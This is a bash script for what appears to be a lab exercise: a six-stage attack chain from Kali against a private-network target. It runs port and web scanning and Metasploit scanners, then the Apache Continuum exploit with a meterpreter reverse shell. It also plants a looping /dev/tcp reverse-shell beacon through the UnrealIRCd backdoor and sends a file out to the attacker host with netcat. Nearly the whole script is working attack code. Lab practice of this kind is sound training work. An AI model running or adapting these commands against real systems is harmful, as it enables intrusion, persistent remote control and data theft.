#!/bin/bash
# Kali: Part 4, a six stage attack chain against the target with a custom C2 channel and an exfiltration step.
set -u
T=192.168.56.20
L=192.168.56.10
D=/tmp/p4
mkdir -p $D; rm -f $D/*.log $D/*.rc

echo "=== 4.1 reconnaissance ==="
nmap -sS -Pn -T4 --min-rate 800 -p- $T -oN /tmp/p4-nmap.txt > /dev/null 2>&1
echo "open ports found: $(grep -cE '^[0-9]+/tcp +open' /tmp/p4-nmap.txt)"
grep -E '^[0-9]+/tcp +open' /tmp/p4-nmap.txt | head -20

echo "=== 4.2 web enumeration ==="
timeout 300 nikto -h http://$T/ -nointeractive -o /tmp/p4-nikto.txt > /tmp/p4-nikto-run.log 2>&1
echo "nikto rc=$?"
grep -E '^\+ /' /tmp/p4-nikto.txt | head -15
echo "nikto findings: $(grep -cE '^\+ /' /tmp/p4-nikto.txt)"

echo "=== 4.3 vulnerability scan with auxiliary modules ==="
cat > $D/scan.rc <<'RC'
setg RHOSTS 192.168.56.20
use auxiliary/scanner/ftp/anonymous
set RPORT 21
run
use auxiliary/scanner/smb/smb_version
run
use auxiliary/scanner/http/http_version
set RPORT 80
run
use auxiliary/scanner/ssh/ssh_version
run
exit -y
RC
timeout 300 msfconsole -q -n -r $D/scan.rc </dev/null > $D/scan.log 2>&1
grep -E 'Anonymous|anonymous|SMB|HTTP|SSH|Host|successful|FTP' $D/scan.log | head -25

echo "=== 4.4 initial foothold ==="
cat > $D/foothold.rc <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
use exploit/linux/http/apache_continuum_cmd_exec
set RPORT 8080
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LPORT 4446
set ExitOnSession false
exploit -j
sleep 50
sessions -l
exit -y
RC
timeout 300 msfconsole -q -n -r $D/foothold.rc </dev/null > $D/foothold.log 2>&1
grep -E 'session [0-9]+ opened|Exploit completed|Exploit failed|Sending stage' $D/foothold.log | tail -5
echo "foothold sessions: $(grep -cE 'session [0-9]+ opened' $D/foothold.log)"

echo "=== 4.5 post exploitation ==="
cat > $D/post.rc <<'RC'
sessions -l
use post/multi/gather/env
set SESSION 1
run
use post/linux/gather/enum_system
set SESSION 1
run
exit -y
RC
timeout 240 msfconsole -q -n -r $D/post.rc </dev/null > $D/post.log 2>&1
grep -E '\[\+\]|PATH|USER|Kernel|Release|Distribution|Running|session' $D/post.log | head -25

echo "=== 4.6 persistent C2 channel ==="
# The beacon is planted through the UnrealIRCd backdoor with a generic command payload,
# so that the channel is an outbound connection from the victim on a port no service uses.
( timeout 180 nc -lvnp 4445 > /tmp/p4-beacon.txt 2>/tmp/p4-beacon.err ) &
NCPID=$!
sleep 3
cat > $D/c2.rc <<'RC'
setg RHOSTS 192.168.56.20
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RPORT 6697
set PAYLOAD cmd/unix/generic
set CMD "nohup bash -c 'echo MS3LAB-EXFIL > /tmp/ms3lab-exfil.bin; head -c 180000 /dev/urandom >> /tmp/ms3lab-exfil.bin; while true; do bash -i >& /dev/tcp/192.168.56.10/4445 0>&1; sleep 30; done' >/dev/null 2>&1 &"
set ExitOnSession false
run
sleep 75
exit -y
RC
timeout 240 msfconsole -q -n -r $D/c2.rc </dev/null > $D/c2.log 2>&1
grep -E 'session|Sending|Exploit' $D/c2.log | tail -5
echo "beacon connections observed on the attacker:"
grep -cE 'Connection received' /tmp/p4-beacon.err 2>/dev/null || true
sleep 20
kill $NCPID 2>/dev/null
echo "beacon file on the attacker: $(wc -c < /tmp/p4-beacon.txt 2>/dev/null || echo 0) bytes"

echo "=== 4.7 exfiltration simulation ==="
( timeout 120 nc -lvnp 9001 > /tmp/p4-exfil-received.bin 2>/tmp/p4-exfil.err ) &
XPID=$!
sleep 3
cat > $D/exfil.rc <<'RC'
setg RHOSTS 192.168.56.20
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RPORT 6697
set PAYLOAD cmd/unix/generic
set CMD "cat /tmp/ms3lab-exfil.bin | nc 192.168.56.10 9001"
set ExitOnSession false
run
sleep 40
exit -y
RC
timeout 180 msfconsole -q -n -r $D/exfil.rc </dev/null > $D/exfil.log 2>&1
grep -E 'session|Sending|Exploit' $D/exfil.log | tail -3
sleep 15
kill $XPID 2>/dev/null
echo "received on the attacker: $(wc -c < /tmp/p4-exfil-received.bin 2>/dev/null || echo 0) bytes"
head -c 60 /tmp/p4-exfil-received.bin 2>/dev/null | strings | head -2
echo "=== END PART 4 ==="
